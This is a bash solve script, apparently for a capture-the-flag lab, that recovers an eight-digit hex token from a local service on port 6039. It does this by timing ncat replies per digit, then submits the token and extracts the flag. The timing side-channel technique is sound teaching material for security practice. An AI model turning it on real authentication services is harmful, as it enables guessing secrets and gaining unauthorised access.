#!/usr/bin/env bash
# 39 Timing attack from a Kali terminal: bash's \$EPOCHREALTIME (microseconds) around each ncat request.
# For each position keep the hex digit with the slowest reply (best of 2 to filter noise).
set -eu            # (no pipefail: `cmd | head` would abort on SIGPIPE)
exec 2>&1        # tool notes on stderr appear in order with the rest
coproc NC { ncat 127.0.0.1 6039; }
exec {IN}<&"${NC[0]}" {OUT}>&"${NC[1]}"
read -t 5 -r _ <&$IN
us() { local t0=$EPOCHREALTIME; printf 'check %s\n' "$1" >&$OUT; read -t 5 -r R <&$IN; local t1=$EPOCHREALTIME
       echo $(( 10#${t1/./} - 10#${t0/./} )); }
known=""
for pos in 0 1 2 3 4 5 6 7; do
  best=""; bt=0
  for ch in 0 1 2 3 4 5 6 7 8 9 a b c d e f; do
    g=$(printf '%-8s' "$known$ch" | tr ' ' x)
    a=$(us "$g"); b=$(us "$g"); t=$(( a < b ? a : b ))
    (( t > bt )) && { bt=$t; best=$ch; }
  done
  known+=$best; echo "    pos $pos: '$best' $((bt / 1000)) ms"
done
printf 'check %s\n' "$known" >&$OUT; read -t 5 -r R <&$IN
echo "    token $known -> $R" | tee /tmp/pt.txt
echo "[+] FLAG: $(grep -ao 'FLAG{[^}]*}' /tmp/pt.txt | head -1)"
